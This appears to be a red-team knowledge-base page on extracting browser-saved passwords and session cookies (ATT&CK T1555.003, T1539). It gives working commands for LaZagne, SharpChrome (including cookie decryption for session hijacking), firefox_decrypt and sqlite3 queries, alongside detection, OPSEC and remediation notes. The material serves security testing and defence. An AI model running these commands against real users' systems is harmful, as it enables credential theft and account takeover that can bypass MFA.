---
id: CA-BROWSER-CREDS
title: "Browser-Stored Credential & Cookie Extraction"
category: credential-access
attack: ["T1555.003", "T1539"]
platforms: ["windows", "linux", "macos"]
tags: ["dpapi", "chrome", "firefox", "lazagne", "cookies"]
tools: ["LaZagne", "SharpChrome", "SharpDPAPI", "firefox_decrypt"]
risk: medium
---
# Browser-Stored Credential & Cookie Extraction

> **ATT&CK:** T1555.003, T1539 · **Category:** Credential Access · **Platforms:** windows, linux, macos · **OPSEC risk:** medium

## Overview

Browsers persist saved logins and session cookies in local profile stores: Chromium (Chrome/Edge) keeps them in SQLite 'Login Data'/'Cookies' encrypted with an AES key wrapped by DPAPI (in 'Local State'); Firefox uses logins.json keyed by key4.db. In a user-context foothold you extract these to recover passwords and steal live session cookies, enabling account takeover that can bypass MFA. It runs at normal user privilege for the current user's own data.

## Commands

```bash
# LaZagne runs every module (browsers, mail, wifi, etc.) and decrypts the current user's stored creds.
LaZagne.exe all
# GhostPack SharpChrome: decrypt Chrome/Edge saved logins via the current user's DPAPI masterkey.
SharpChrome.exe logins /unprotect
# Decrypt Chromium cookies for session hijacking (the /format:json output imports straight into a Cookie-Editor-style extension).
SharpChrome.exe cookies /unprotect /format:json
# Decrypt Firefox logins.json using key4.db (works cross-platform).
python3 firefox_decrypt.py ~/.mozilla/firefox/<PROFILE>
# Windows: copy the SQLite store first (the live file is locked while the browser is running).
copy "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data" loot.db
# Read the records; password_value stays DPAPI/AES-GCM encrypted until decrypted with the key above.
sqlite3 loot.db "SELECT origin_url,username_value,password_value FROM logins;"
```

## Detection & OPSEC

Mostly user-space and low-privilege, so it avoids LSASS-grade alerts, but modern EDR increasingly flags non-browser processes opening 'Login Data', 'Cookies', 'Local State' or key4.db, and flags DPAPI masterkey access by unexpected processes. LaZagne, SharpChrome and SharpDPAPI are AV/EDR-signatured. Copying profile files and spawning sqlite3/rundll32 generates file-access (Sysmon EID 11/1) and FIM telemetry. Chrome's App-Bound Encryption (v127+) causes additional, detectable elevation/IPC behaviour when attackers try to defeat it.

## Remediation

Prefer an enterprise password manager/passkeys over browser-saved passwords, and disable in-browser password saving by policy (e.g. Chrome PasswordManagerEnabled=0). Keep Chromium current to benefit from App-Bound Encryption, shorten SSO/session lifetimes and bind sessions to device so stolen cookies expire or fail. Deploy EDR rules that alert when non-browser processes read browser credential stores or DPAPI masterkeys, and enforce phishing-resistant MFA (FIDO2) to blunt cookie theft.

## References

- https://attack.mitre.org/techniques/T1555/003/
- https://github.com/GhostPack/SharpDPAPI
- https://book.hacktricks.xyz/windows-hardening/stealing-credentials/credentials-protections

